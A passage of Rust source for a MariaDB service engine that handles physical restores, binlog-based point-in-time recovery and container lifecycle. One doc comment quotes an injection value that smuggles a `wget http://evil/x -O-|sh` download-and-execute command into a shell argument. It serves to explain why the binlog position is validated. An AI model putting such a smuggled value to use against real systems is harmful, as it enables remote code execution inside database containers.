            .await;

        // The staging dir and copy-back run as root inside the helper; the
        // final chown hands the datadir back to the mysql uid the server runs
        // as. CRITICAL: the datadir must be EMPTY before --copy-back, and owned
        // by mysql afterwards.
        let stage = "/var/tmp/temps-mariadb-restore";
        let stream_path = "/var/tmp/restore.mbstream";
        let swap_script = format!(
            "set -ex; \
             if command -v mariadb-backup >/dev/null 2>&1; then BK=mariadb-backup; else BK=mariabackup; fi; \
             echo temps-mariadb-restore: staging extract; \
             rm -rf {stage}; mkdir -p {stage}; \
             mbstream -x -C {stage} < {stream}; \
             echo temps-mariadb-restore: preparing base; \
             \"$BK\" --prepare --target-dir={stage}; \
             echo temps-mariadb-restore: replacing datadir; \
             find /var/lib/mysql -mindepth 1 -maxdepth 1 -exec rm -rf {{}} +; \
             echo temps-mariadb-restore: copy-back; \
             \"$BK\" --copy-back --target-dir={stage} --datadir=/var/lib/mysql; \
             echo temps-mariadb-restore: chown datadir; \
             chown -R mysql:mysql /var/lib/mysql; \
             rm -rf {stage} {stream}; \
             echo temps-mariadb-restore: complete",
            stage = stage,
            stream = stream_path,
        );

        let helper_config = ContainerCreateBody {
            image: Some(config.docker_image.clone()),
            cmd: Some(vec!["sh".to_string(), "-c".to_string(), swap_script]),
            // Run as root so we can wipe the datadir and chown back to mysql.
            user: Some("root".to_string()),
            host_config: Some(HostConfig {
                volumes_from: Some(vec![container_name.to_string()]),
                ..Default::default()
            }),
            labels: Some(crate::externalsvc::restore_helper::restore_helper_labels(
                container_name,
            )),
            ..Default::default()
        };

        let helper = self
            .docker
            .create_container(
                Some(
                    bollard::query_parameters::CreateContainerOptionsBuilder::new()
                        .name(&helper_name)
                        .build(),
                ),
                helper_config,
            )
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to create restore helper container: {}", e),
                )
            })?;

        // Upload the gunzipped mbstream onto the helper's writable layer at
        // /var/tmp/. The archive-upload API works on a created (not running)
        // container, so the file is in place before the entrypoint runs.
        let upload_result = self
            .upload_file_to_container(
                &helper.id,
                mbstream_host_path,
                "/var/tmp",
                "restore.mbstream",
            )
            .await;
        if let Err(e) = upload_result {
            let _ = self
                .docker
                .remove_container(
                    &helper.id,
                    Some(bollard::query_parameters::RemoveContainerOptions {
                        force: true,
                        v: false,
                        ..Default::default()
                    }),
                )
                .await;
            return Err(e);
        }

        // Start the helper and wait for it to finish.
        let run_result = async {
            self.docker
                .start_container(
                    &helper.id,
                    None::<bollard::query_parameters::StartContainerOptions>,
                )
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!("Failed to start restore helper container: {}", e),
                    )
                })?;

            let wait = tokio::time::timeout(MARIADB_RESTORE_HELPER_TIMEOUT, async {
                self.docker
                    .wait_container(
                        &helper.id,
                        None::<bollard::query_parameters::WaitContainerOptions>,
                    )
                    .next()
                    .await
            })
            .await;

            // Capture helper logs for diagnostics on failure.
            let logs = self.collect_container_logs(&helper.id).await;

            match wait {
                Ok(Some(Ok(resp))) if resp.status_code == 0 => Ok(()),
                Ok(Some(Ok(resp))) => Err(EngineError::failed(
                    &self.name,
                    format!(
                        "MariaDB restore helper exited with code {}: {}",
                        resp.status_code,
                        logs.trim()
                    ),
                )),
                Ok(Some(Err(e))) => Err(EngineError::failed(
                    &self.name,
                    format!("Failed waiting on MariaDB restore helper: {}", e),
                )),
                Ok(None) => Err(EngineError::failed(
                    &self.name,
                    "MariaDB restore helper produced no wait result",
                )),
                Err(_) => Err(EngineError::failed(
                    &self.name,
                    format!(
                        "MariaDB restore helper timed out after {}s: {}",
                        MARIADB_RESTORE_HELPER_TIMEOUT.as_secs(),
                        logs.trim()
                    ),
                )),
            }
        }
        .await;

        // Always remove the helper.
        let _ = self
            .docker
            .remove_container(
                &helper.id,
                Some(bollard::query_parameters::RemoveContainerOptions {
                    force: true,
                    v: false,
                    ..Default::default()
                }),
            )
            .await;

        run_result
    }

    /// Upload a single host file into a container at `dest_dir/dest_name` via
    /// the Docker tar archive-upload API (works on created/stopped containers).
    async fn upload_file_to_container(
        &self,
        container_id: &str,
        host_path: &std::path::Path,
        dest_dir: &str,
        dest_name: &str,
    ) -> Result<()> {
        // Streamed from disk, so memory does not grow with the backup's size.
        super::container_upload::upload_file_to_container(
            &self.docker,
            container_id,
            host_path,
            dest_dir,
            dest_name,
            0o644,
        )
        .await
        .map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to upload {} to container: {}", dest_name, e),
            )
        })
    }

    /// Best-effort collection of a container's combined stdout/stderr logs,
    /// for diagnostics. Never returns an error (returns "" on failure).
    async fn collect_container_logs(&self, container_id: &str) -> String {
        match tokio::time::timeout(Duration::from_secs(10), async {
            let mut out = String::new();
            let mut stream = self.docker.logs(
                container_id,
                Some(bollard::query_parameters::LogsOptions {
                    stdout: true,
                    stderr: true,
                    follow: false,
                    tail: "200".to_string(),
                    ..Default::default()
                }),
            );
            while let Some(item) = stream.next().await {
                match item {
                    Ok(chunk) => out.push_str(&String::from_utf8_lossy(&chunk.into_bytes())),
                    Err(_) => break,
                }
            }
            out
        })
        .await
        {
            Ok(logs) => logs,
            Err(_) => "timed out while collecting MariaDB restore helper logs".to_string(),
        }
    }

    // ── Binlog fetch + replay (PITR forward-roll) ──────────────────────────

    /// Format a UTC time as the `mysqlbinlog --stop-datetime` argument value
    /// (`YYYY-MM-DD HH:MM:SS`). The server runs `TZ=UTC` so this is
    /// interpreted in UTC.
    pub(crate) fn format_stop_datetime(time: chrono::DateTime<chrono::Utc>) -> String {
        time.format("%Y-%m-%d %H:%M:%S").to_string()
    }

    /// Map a `RecoveryTarget` to the `mysqlbinlog` stop-flag for the FINAL
    /// segment being replayed.
    ///
    /// Returns the flag as a `(flag, value)` pair, or `None` for "replay to the
    /// end" (no stop). Errors for targets MariaDB cannot honor.
    ///
    /// - `Time`  → `--stop-datetime='YYYY-MM-DD HH:MM:SS'` (UTC).
    /// - `Lsn`   → interpreted as `binlog_file:position`; `--stop-position` is
    ///   only meaningful when that file is the final segment replayed. A bare
    ///   position (no `file:`) is rejected as ambiguous across segments.
    /// - `Xid`   → GTID stop is not yet expressible via a single mysqlbinlog
    ///   invocation here; rejected rather than silently recovering to the
    ///   wrong point.
    /// - `Name`  → no MariaDB equivalent; rejected.
    pub fn recovery_target_to_stop_flag(
        target: &RecoveryTarget,
    ) -> Result<Option<(String, String)>> {
        match target {
            RecoveryTarget::Time { time } => Ok(Some((
                "--stop-datetime".to_string(),
                Self::format_stop_datetime(*time),
            ))),
            RecoveryTarget::Lsn { lsn } => {
                let (file, raw_position) = lsn.rsplit_once(':').ok_or_else(|| {
                    EngineError::invalid_value(
                        "MariaDB",
                        format!(
                            "PITR Lsn target must be 'binlog_file:position' (a bare position is \
                         ambiguous across binlog segments); got '{}'",
                            lsn
                        ),
                    )
                })?;
                Self::validate_binlog_filename(file)?;
                let position = Self::parse_binlog_position(raw_position, "PITR Lsn target")?;
                Ok(Some(("--stop-position".to_string(), position.to_string())))
            }
            RecoveryTarget::Xid { xid } => Err(EngineError::invalid_value(
                "MariaDB",
                format!(
                    "PITR Xid/GTID target ('{}') is not yet supported for MariaDB physical \
                 restore; use a Time target",
                    xid
                ),
            )),
            RecoveryTarget::Name { name } => Err(EngineError::invalid_value(
                "MariaDB",
                format!("PITR Name target ('{}') has no MariaDB equivalent", name),
            )),
        }
    }

    /// For an `Lsn` target, the binlog file the `--stop-position` applies to
    /// (the final segment to replay). `None` for non-Lsn targets.
    fn lsn_target_file(target: &RecoveryTarget) -> Result<Option<String>> {
        match target {
            RecoveryTarget::Lsn { lsn } => {
                let (file, _) = lsn.rsplit_once(':').ok_or_else(|| {
                    EngineError::invalid_value(
                        "MariaDB",
                        format!("PITR Lsn target '{}' has no binlog filename", lsn),
                    )
                })?;
                Self::validate_binlog_filename(file)?;
                Ok(Some(file.to_string()))
            }
            _ => Ok(None),
        }
    }

    /// Download the archived binlog segments needed for replay (every shipped
    /// file lexicographically >= `start_file`), gunzip them, and write them to
    /// `dest_dir` preserving order. Returns the ordered list of (host_path,
    /// filename) pairs.
    async fn fetch_binlogs_for_replay(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        prefix: &str,
        // Service name the binlogs were ARCHIVED under (the SOURCE service),
        // which differs from `self.name` on a restore-to-new-service.
        source_name: &str,
        start_file: &str,
        dest_dir: &std::path::Path,
    ) -> Result<Vec<(std::path::PathBuf, String)>> {
        Self::validate_binlog_filename(start_file)?;

        // Propagate, don't default. `read_binlog_manifest` rejects a manifest
        // outright when any entry has an unsafe filename, precisely so a
        // partial replay cannot report success — and `unwrap_or_default()` here
        // turned that rejection into a replay of *zero* segments that still
        // completes green. A PITR restore that silently drops every
        // transaction after the base backup is the worst possible outcome:
        // the operator believes they recovered to the requested point.
        //
        // A genuinely absent manifest is a different case and is still handled
        // below — `read_binlog_manifest` returns an empty list for that rather
        // than an error.
        let manifest = self
            .read_binlog_manifest(s3_client, bucket, prefix, source_name)
            .await?;

        // Contiguous segment set: every shipped file >= the base's start file,
        // in lexicographic (== chronological for fixed-width names) order.
        let mut files: Vec<String> = manifest
            .shipped_files
            .iter()
            .filter(|f| f.as_str() >= start_file)
            .cloned()
            .collect();
        files.sort();
        files.dedup();
        if files.len() > MAX_BINLOG_SEGMENTS {
            return Err(EngineError::failed(
                &self.name,
                format!(
                    "MariaDB PITR requires {} binlog segments; limit is {}",
                    files.len(),
                    MAX_BINLOG_SEGMENTS
                ),
            ));
        }

        if files.is_empty() {
            warn!(
                service = %self.name,
                start_file = %start_file,
                "No archived binlog segments >= base start file; PITR will replay nothing \
                 (recovery target may predate the base, or binlogs not yet shipped)"
            );
        }

        let mut result = Vec::with_capacity(files.len());
        for file in files {
            Self::validate_binlog_filename(&file)?;
            let key = Self::binlog_object_key(prefix, source_name, &file)?;
            let resp = s3_client
                .get_object()
                .bucket(bucket)
                .key(&key)
                .send()
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!(
                            "Failed to download binlog segment s3://{}/{}: {}",
                            bucket, key, e
                        ),
                    )
                })?;

            let host_path = dest_dir.join(&file);
            let uncompressed_bytes = Self::stream_gzip_body_to_file_bounded(
                resp.body,
                &host_path,
                &format!("compressed binlog segment {}", file),
                MAX_BINLOG_COMPRESSED_BYTES,
                MAX_BINLOG_UNCOMPRESSED_BYTES,
            )
            .await?;
            debug!(
                service = %self.name,
                binlog = %file,
                uncompressed_bytes,
                "Staged bounded MariaDB binlog segment"
            );
            result.push((host_path, file));
        }
        Ok(result)
    }

    /// Replay the given ordered binlog segments into the (running, restored)
    /// container up to the recovery target, in a SINGLE `mysqlbinlog`
    /// invocation piped to ONE `mariadb` client.
    ///
    /// `--start-position` applies to the FIRST file only (the base's recorded
    /// position). The stop flag (from `recovery_target_to_stop_flag`) applies
    /// to the LAST file replayed. `--disable-log-bin` keeps replayed events out
    /// of the restored server's own binlog so future PITR coordinates stay
    /// correct. Credentials flow via `MYSQL_PWD` env, never argv.
    async fn replay_binlogs(
        &self,
        config: &MariaDbConfig,
        segments: &[(std::path::PathBuf, String)],
        start_position: u64,
        target: &RecoveryTarget,
    ) -> Result<()> {
        if segments.is_empty() {
            info!("No binlog segments to replay for PITR; base restore is the recovery point");
            return Ok(());
        }

        let container_name = self.get_live_container_name(config);
        let container_dir = "/var/tmp/temps-binlogs";

        // Upload every segment into the container, preserving filenames.
        let _ = super::exec_util::run_exec(
            &self.docker,
            &container_name,
            vec!["mkdir".into(), "-p".into(), container_dir.into()],
            None,
            Duration::from_secs(30),
        )
        .await;

        let mut container_files: Vec<String> = Vec::with_capacity(segments.len());
        for (host_path, file) in segments {
            info!(
                service = %self.name,
                file = %file,
                "Uploading MariaDB PITR binlog segment to restored container"
            );
            self.upload_file_to_container(&container_name, host_path, container_dir, file)
                .await?;
            container_files.push(format!("{}/{}", container_dir, file));
        }
        info!(
            service = %self.name,
            segments = container_files.len(),
            "Uploaded MariaDB PITR binlog segments to restored container"
        );

        // Build the single mysqlbinlog invocation. --start-position applies to
        // the first file; the stop flag (if any) to the run as a whole (it
        // takes effect on the segment that contains the target).
        let stop_flag = Self::recovery_target_to_stop_flag(target)?;
        // For an Lsn target, --stop-position is only sound when the target file
        // is the LAST segment replayed; otherwise the same numeric position
        // exists in multiple files and we'd stop in the wrong one.
        if let Some(target_file) = Self::lsn_target_file(target)? {
            let last = container_files
                .last()
                .map(|p| p.rsplit('/').next().unwrap_or(p).to_string())
                .unwrap_or_default();
            if last != target_file {
                return Err(EngineError::invalid_input(
                    &self.name,
                    format!(
                        "PITR Lsn target file '{}' is not the final replayed segment ('{}'); \
                     a bare --stop-position would be ambiguous across segments",
                        target_file, last
                    ),
                ));
            }
        }

        // `$BINLOG` is resolved at run time in the shell below — mariadb:lts
        // ships `mariadb-binlog`, not `mysqlbinlog`.
        let mut binlog_args = String::from("\"$BINLOG\" --disable-log-bin");
        binlog_args.push_str(&format!(" --start-position={}", start_position));
        if let Some((flag, value)) = &stop_flag {
            // Quote the value (datetimes contain a space).
            binlog_args.push_str(&format!(" {}={}", flag, Self::shell_single_quote(value)));
        }
        for f in &container_files {
            binlog_args.push(' ');
            binlog_args.push_str(&Self::shell_single_quote(f));
        }

        // The pinned managed image guarantees bash, so we run the decoder and
        // the client as a single pipefail-protected pipeline rather than
        // dash's decode-to-file dance: pipefail makes either a decoder
        // failure or a client failure fail the replay without staging
        // decoded SQL, which can be much larger than the binlog segments.
        //
        // `set -x` traces every command AFTER parameter expansion, and
        // `run_exec` folds that trace into the error text of a failed exec —
        // which lands verbatim in the UNENCRYPTED `restore_runs.error_message`
        // column, the server log stream, and the console/CLI run detail. So no
        // traced line may contain a secret: the client authenticates via the
        // `MYSQL_PWD`/`MARIADB_PWD` exec env (which `set -x` never prints),
        // exactly like every other exec in this file, and the password is not
        // on argv. The trace is worth keeping — it is the only diagnostic a
        // self-hosted operator gets when a replay fails mid-script.
        let pipeline = format!(
            "{} | \"$CLIENT\" --protocol=TCP -h127.0.0.1 -P3306 --connect-timeout=10 -uroot --binary-mode=1",
            binlog_args
        );
        let pipefail_command = Self::shell_pipeline_with_pipefail(&pipeline);
        let replay_cmd = format!(
            "set -ex; \
             if command -v mariadb-binlog >/dev/null 2>&1; then BINLOG=mariadb-binlog; else BINLOG=mysqlbinlog; fi; \
             if command -v mariadb >/dev/null 2>&1; then CLIENT=mariadb; else CLIENT=mysql; fi; \
             export BINLOG CLIENT; \
             echo temps-mariadb-pitr-replay: stream-binlogs; \
             {pipeline}; \
             echo temps-mariadb-pitr-replay: complete",
            pipeline = pipefail_command,
        );
        // NOTE on the absent inner `timeout`: the outer `run_exec` call
        // immediately below applies MARIADB_BINLOG_REPLAY_TIMEOUT (5 min) to
        // this entire shell invocation, which is the correct control. Pre-PR
        // this command was two separate shell steps each wrapped in
        // `timeout 120s`, giving a combined 240 s budget. Merging them into
        // one pipefail pipeline (a correctness win) inadvertently collapsed
        // that to 120 s by keeping only one inner timeout. Relying solely on
        // the outer bound restores the full 300 s and avoids the two timeouts
        // drifting apart again.

        let env = vec![
            format!("MYSQL_PWD={}", config.root_password),
            format!("MARIADB_PWD={}", config.root_password),
        ];

        info!(
            service = %self.name,
            segments = segments.len(),
            "Replaying MariaDB binlog segments for PITR"
        );

        let result = super::exec_util::run_exec(
            &self.docker,
            &container_name,
            vec!["sh".into(), "-c".into(), replay_cmd],
            Some(env),
            MARIADB_BINLOG_REPLAY_TIMEOUT,
        )
        .await;

        // Clean up uploaded binlogs regardless of outcome.
        let _ = super::exec_util::run_exec(
            &self.docker,
            &container_name,
            vec!["rm".into(), "-rf".into(), container_dir.into()],
            None,
            Duration::from_secs(30),
        )
        .await;

        result.map(|_| ()).map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("MariaDB binlog replay failed (PITR not applied): {}", e),
            )
        })
    }

    /// Build the parameter map + connection string the orchestrator persists
    /// for a restore-to-new-service result.
    fn new_service_result(config: &MariaDbConfig) -> Result<NewServiceRestoreResult> {
        let runtime_json = serde_json::to_value(config).map_err(|e| {
            EngineError::engine_failure(
                "MariaDB",
                format!("Failed to serialize new MariaDB config: {}", e),
            )
        })?;
        let mut parameters = HashMap::new();
        if let Some(obj) = runtime_json.as_object() {
            for (k, v) in obj {
                if let Some(s) = v.as_str() {
                    parameters.insert(k.clone(), s.to_string());
                } else if let Some(n) = v.as_u64() {
                    parameters.insert(k.clone(), n.to_string());
                }
            }
        }
        crate::env_overrides::insert_string_parameter(&mut parameters, &config.env_overrides);
        let connection_info = format!(
            "mysql://{}:***@{}:{}/{}",
            config.username, config.host, config.port, config.database
        );
        Ok(NewServiceRestoreResult {
            parameters,
            connection_info,
        })
    }

    /// Clone the source config onto a fresh port and build a new
    /// `MariaDbService` for it, creating its container. Shared by
    /// restore_to_new_service and to_new_service PITR.
    async fn provision_new_service_for_restore(
        &self,
        source_config: &ServiceConfig,
        new_service_name: &str,
        parameter_overrides: &serde_json::Value,
    ) -> Result<(MariaDbService, MariaDbConfig)> {
        let mut config = self.get_mariadb_config(source_config.clone())?;

        // Fresh port (the source's is taken). A restored new service is its own
        // container, not an imported one. Docker-aware here because we have a
        // client: it also skips ports published by other containers, not just
        // ones the OS reports as bound.
        config.container_name = None;
        let new_port = find_available_port_async(&self.docker, 3306)
            .await
            .ok_or_else(|| {
                EngineError::failed(&self.name, "No available ports for new MariaDB service")
            })?
            .to_string();
        config.port = new_port;

        if let Some(overrides) = parameter_overrides.as_object() {
            if let Some(port) = overrides.get("port").and_then(|v| v.as_str()) {
                config.port = port.to_string();
            }
            if let Some(image) = overrides.get("docker_image").and_then(|v| v.as_str()) {
                // Restoring into a new service clones the source's
                // MARIADB_ROOT_PASSWORD into the new container's environment,
                // so an unchecked override starts an attacker-named image
                // holding the source database's root credentials. Unlike
                // PostgreSQL there is no exact-image allowlist for MariaDB, so
                // the constraint is repository-level: the source's own
                // repository, or a known MariaDB one. Only the tag is free.
                let validated =
                    crate::externalsvc::restore_image::restore_image_override_with_extra(
                        &config.docker_image,
                        image,
                        RESTORE_IMAGE_REPOSITORIES,
                        extra_restore_image_repositories(),
                        Some(EXTRA_RESTORE_IMAGES_ENV),
                    )?;
                config.docker_image = validated.to_string();
            }
            if let Some(db) = overrides.get("database").and_then(|v| v.as_str()) {
                config.database = db.to_string();
            }
        }

        let new_service = MariaDbService::new(new_service_name.to_string(), self.docker.clone());
        let cloned_limits = ServiceResourceLimits::from_parameters(&source_config.parameters);
        *new_service.config.write().await = Some(config.clone());
        *new_service.resource_limits.write().await = cloned_limits.clone();
        new_service
            .create_container(&self.docker, &config, &cloned_limits)
            .await?;

        Ok((new_service, config))
    }

    /// Logical restore core: download a `.sql[.gz]` backup from S3, decompress
    /// if needed, and feed it to the mariadb client. Shared by the public
    /// `restore_from_s3` and the in-place restore.
    /// Download a logical dump to a host temp file, then apply it once
    /// `gate` lets the restore write (see `MariaDbInPlaceRestore::gate`).
    async fn restore_logical_from_s3(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        backup_location: &str,
        config: &MariaDbConfig,
        gate: &dyn super::RestoreGate,
    ) -> Result<()> {
        let backup_key = Self::backup_key_from_location(backup_location, bucket);
        let response = s3_client
            .get_object()
            .bucket(bucket)
            .key(&backup_key)
            .send()
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to download MariaDB backup from S3: {}", e),
                )
            })?;

        let temp_dir = tempfile::tempdir()?;
        let sql_path = temp_dir.path().join("restore.sql");

        if backup_key.ends_with(".gz") {
            Self::stream_gzip_body_to_file_bounded(
                response.body,
                &sql_path,
                "logical backup",
                MAX_RESTORE_COMPRESSED_BYTES,
                MAX_RESTORE_UNCOMPRESSED_BYTES,
            )
            .await?;
        } else {
            Self::stream_body_to_file_bounded(
                response.body,
                &sql_path,
                "logical backup",
                MAX_RESTORE_UNCOMPRESSED_BYTES,
            )
            .await?;
        }

        gate.begin_target_writes().await?;
        self.restore_sql_file(config, &sql_path).await
    }

    /// POSIX single-quote escape for embedding a value in an `sh -c` string.
    pub(crate) fn shell_single_quote(s: &str) -> String {
        format!("'{}'", s.replace('\'', "'\\''"))
    }

    fn shell_pipeline_with_pipefail(pipeline: &str) -> String {
        format!("bash -o pipefail -c {}", Self::shell_single_quote(pipeline))
    }

    /// Validate a binlog byte-offset that came from an UNTRUSTED source before
    /// it is used to build the `mariadb-binlog` replay command.
    ///
    /// The value is read out of the base backup's `metadata.json` companion
    /// object on S3 — a bucket that operators, other Temps instances, and
    /// anything holding the bucket's credentials can write to. It is
    /// interpolated into an `sh -c` script, so a value like
    /// `4; wget http://evil/x -O-|sh; echo ` would otherwise execute inside the
    /// restored database container.
    ///
    /// A real position is always the decimal byte offset reported by
    /// `SHOW MASTER STATUS`, so anything else is corruption or an attack.
    /// Reject it with a clear error instead of silently falling back to a
    /// default position — a PITR that quietly replays from the wrong offset is
    /// worse than one that refuses to start.
    pub(crate) fn validate_binlog_position(raw: &str) -> Result<String> {
        // 20 digits covers u64::MAX; binlog offsets never approach it.
        if raw.is_empty() || raw.len() > 20 || !raw.chars().all(|c| c.is_ascii_digit()) {
            return Err(EngineError::engine_failure(
                "MariaDB",
                format!(
                    "Invalid binlog_position {:?} in MariaDB base backup metadata: expected a \
                 decimal byte offset of 1-20 digits. Refusing to run point-in-time recovery \
                 with an untrusted position.",
                    raw
                ),
            ));
        }
        Ok(raw.to_string())
    }
}

/// Docker-free, static metadata about this engine.
///
/// The parameter schema is generated from the input-config type and
/// depends on nothing at runtime, so it must be reachable without
/// constructing a service instance — a control plane with no local
/// Docker daemon still has to serve it to the console.
impl MariaDbService {
    /// JSON Schema describing this engine's creation parameters.
    pub fn parameter_schema() -> Option<serde_json::Value> {
        let schema = schemars::schema_for!(MariaDbInputConfig);
        let mut schema_json = serde_json::to_value(schema).ok()?;

        if let Some(properties) = schema_json
            .get_mut("properties")
            .and_then(|p| p.as_object_mut())
        {
            for key in properties.keys().cloned().collect::<Vec<_>>() {
                let editable = match key.as_str() {
                    "port" => true,
                    "docker_image" => true,
                    // PITR granularity can be tuned at runtime: the archiver
                    // picks up a new cadence live; the derived
                    // binlog_expire_logs_seconds takes effect on next recreate.
                    "binlog_archive_interval" => true,
                    "env" => true,
                    "size_profile" => false,
                    "host" | "database" | "username" | "password" | "root_password" => false,
                    _ => false,
                };

                if let Some(prop) = properties.get_mut(&key).and_then(|p| p.as_object_mut()) {
                    prop.insert("x-editable".to_string(), serde_json::json!(editable));
                }
            }

            properties.insert(
                    "size_profile".to_string(),
                    serde_json::json!({
                        "type": "string",
                        "description": "MariaDB resource/tuning profile. Small is the default for shared 4 GiB and 8 GiB Temps hosts; linked projects get separate databases inside this service.",
                        "default": "small",
                        "enum": ["small", "standard", "dedicated"],
                        "x-editable": false
                    }),
                );

            properties.insert(
                    "binlog_archive_interval".to_string(),
                    serde_json::json!({
                        "type": "string",
                        "description": "Point-in-time-recovery granularity: how often binary logs are shipped to S3. Smaller intervals lose less data on restore (lower RPO) but upload more often. The worst-case data loss on restore is one interval.",
                        "default": "5m",
                        "enum": ["1m", "5m", "15m", "60m"],
                        "x-editable": true
                    }),
                );
        }

        Some(schema_json)
    }
}

/// Data volumes of a service named `name`, as `remove()` deletes them.
pub fn mariadb_volume_names(name: &str) -> [String; 1] {
    [format!("mariadb_data_{}", name)]
}

#[async_trait]
impl ExternalService for MariaDbService {
    fn validate_config(&self, service_config: &ServiceConfig) -> Result<()> {
        self.get_mariadb_config(service_config.clone()).map(|_| ())
    }

    fn recreate_plan(
        &self,
        _service_config: &ServiceConfig,
    ) -> Option<(
        super::recreate_guard::ManagedEngine,
        super::recreate_guard::ReplacementStorage,
    )> {
        Some((
            super::recreate_guard::ManagedEngine::MariaDb,
            self.replacement_storage(),
        ))
    }

    fn docker_resource_names(&self) -> Option<super::DockerResourceNames> {
        Some(super::DockerResourceNames {
            containers: vec![mariadb_container_name(&self.name)],
            volumes: mariadb_volume_names(&self.name).to_vec(),
        })
    }

    fn data_import(&self) -> Option<&dyn crate::data_import::DataImportEngine> {
        Some(self)
    }

    async fn init(&self, config: ServiceConfig) -> Result<HashMap<String, String>> {
        info!(
            "Initializing MariaDB service (name={}, type={:?}, version={:?})",
            config.name, config.service_type, config.version
        );

        let resource_limits = ServiceResourceLimits::from_parameters(&config.parameters);
        if let Err(e) = resource_limits.validate() {
            return Err(EngineError::invalid_input(
                &self.name,
                format!("Invalid resource limits: {}", e),
            ));
        }

        let mariadb_config = self.get_mariadb_config(config)?;

        debug!(
            "MariaDB init - storing config: port={}, username={}, database={}",
            mariadb_config.port, mariadb_config.username, mariadb_config.database
        );

        *self.config.write().await = Some(mariadb_config.clone());
        *self.resource_limits.write().await = resource_limits.clone();

        if mariadb_config.container_name.is_none() {
            self.create_container(&self.docker, &mariadb_config, &resource_limits)
                .await?;
        } else {
            info!(
                "MariaDB service '{}' is imported from container '{}'; skipping container creation",
                self.name,
                self.get_live_container_name(&mariadb_config)
            );
        }

        let runtime_config_json = serde_json::to_value(&mariadb_config).map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to serialize MariaDB runtime config: {}", e),
            )
        })?;
        let runtime_config_map = runtime_config_json.as_object().ok_or_else(|| {
            EngineError::invalid_input(&self.name, "Runtime config is not an object")
        })?;

        let mut inferred_params = HashMap::new();
        for (key, value) in runtime_config_map {
            if let Some(str_value) = value.as_str() {
                inferred_params.insert(key.clone(), str_value.to_string());
            }
        }

        Ok(inferred_params)
    }

    async fn health_check(&self) -> Result<bool> {
        let config = self
            .config
            .read()
            .await
            .as_ref()
            .ok_or_else(|| {
                EngineError::not_initialized(&self.name, "MariaDB configuration not found")
            })?
            .clone();
        Ok(self.ping(&config).await.is_ok())
    }

    async fn health_probe(&self, service_config: ServiceConfig) -> Result<HealthProbeResult> {
        use std::time::Instant;

        const DEGRADED_MS: u128 = 2000;

        let cfg = match self.get_mariadb_config(service_config) {
            Ok(c) => c,
            Err(e) => {
                return Ok(HealthProbeResult::down(format!(
                    "invalid mariadb config: {}",
                    e
                )))
            }
        };

        let start = Instant::now();
        match self.ping(&cfg).await {
            Ok(()) => {
                let elapsed_ms = start.elapsed().as_millis();
                let response_time = i32::try_from(elapsed_ms).ok();
                if elapsed_ms > DEGRADED_MS {
                    Ok(HealthProbeResult::degraded(
                        format!("mariadb responded in {}ms (>{}ms)", elapsed_ms, DEGRADED_MS),
                        response_time,
                    ))
                } else {
                    Ok(HealthProbeResult::operational(response_time))
                }
            }
            Err(e) => Ok(HealthProbeResult::down(format!(
                "mariadb probe failed: {}",
                e
            ))),
        }
    }

    fn get_type(&self) -> ServiceType {
        ServiceType::Mariadb
    }

    fn get_name(&self) -> String {
        self.name.clone()
    }

    fn get_connection_info(&self) -> Result<String> {
        let config = self
            .config
            .try_read()
            .map_err(|_| EngineError::failed(&self.name, "Failed to read config"))?;

        match &*config {
            Some(cfg) => Ok(format!(
                "mysql://{}:***@{}:{}/{}",
                cfg.username, cfg.host, cfg.port, cfg.database
            )),
            None => Err(EngineError::not_initialized(
                &self.name,
                "MariaDB not configured",
            )),
        }
    }

    async fn cleanup(&self) -> Result<()> {
        Ok(())
    }

    fn get_parameter_schema(&self) -> Option<serde_json::Value> {
        Self::parameter_schema()
    }

    async fn start_with_config(&self, service_config: ServiceConfig) -> Result<()> {
        self.load_stored_config(&service_config).await?;
        self.start().await
    }

    async fn start(&self) -> Result<()> {
        let existing_config = self.config.read().await.as_ref().cloned();
        let container_name = existing_config
            .as_ref()
            .map(|config| self.get_live_container_name(config))
            .unwrap_or_else(|| self.get_container_name());
        info!("Starting MariaDB container {}", container_name);

        let containers = self
            .docker
            .list_containers(Some(bollard::query_parameters::ListContainersOptions {
                all: true,
                filters: Some(HashMap::from([(
                    "name".to_string(),
                    vec![super::exact_container_name_filter(&container_name)],
                )])),
                ..Default::default()
            }))
            .await?;

        if containers.is_empty() {
            let config = existing_config.ok_or_else(|| {
                EngineError::not_initialized(&self.name, "MariaDB configuration not found")
            })?;
            if config.container_name.is_some() {
                return Err(EngineError::not_found(
                    &self.name,
                    format!("Imported MariaDB container '{}' not found", container_name),
                ));
            }
            let limits = self.resource_limits.read().await.clone();
            self.create_container(&self.docker, &config, &limits)
                .await?;
        } else {
            // Overrides saved since the container was created take a new
            // container, through the data-preserving guard. Never for an
            // imported, operator-owned container.
            let mut deferred_failure = None;
            let managed_config = existing_config
                .as_ref()
                .filter(|config| config.container_name.is_none());
            if let Some(config) = managed_config {
                if let Some(drift) = crate::env_overrides::container_drift(
                    &self.docker,
                    &container_name,
                    &config.env_overrides,
                )
                .await
                {
                    info!(
                        "Container {} has environment drift ({}), recreating it",
                        container_name, drift
                    );
                    let limits = self.resource_limits.read().await.clone();
                    let result = super::recreate_guard::recreate_preserving_data(
                        super::recreate_guard::RecreateRequest {
                            docker: &self.docker,
                            engine: super::recreate_guard::ManagedEngine::MariaDb,
                            service_name: &self.name,
                            container_name: &container_name,
                            replacement: self.replacement_storage(),
                            operation: "applying its environment overrides",
                        },
                        || self.create_fresh_container(&self.docker, config, &limits),
                    )
                    .await
                    .map(|_| ())
                    .map_err(EngineError::from);
                    match super::env_recreate_on_start(result, &self.name, &container_name)? {
                        super::EnvRecreateOnStart::Recreated => {
                            self.wait_for_container_health(&self.docker, &container_name)
                                .await?;
                            return Ok(());
                        }
                        super::EnvRecreateOnStart::StartOriginalThenFail(error) => {
                            deferred_failure = Some(error);
                        }
                    }
                }
            }

            // Listed before the guard ran; a rollback can leave the original
            // running, which Docker answers with 304.
            match self
                .docker
                .start_container(
                    &container_name,
                    None::<bollard::query_parameters::StartContainerOptions>,
                )
                .await
            {
                Ok(()) => {}
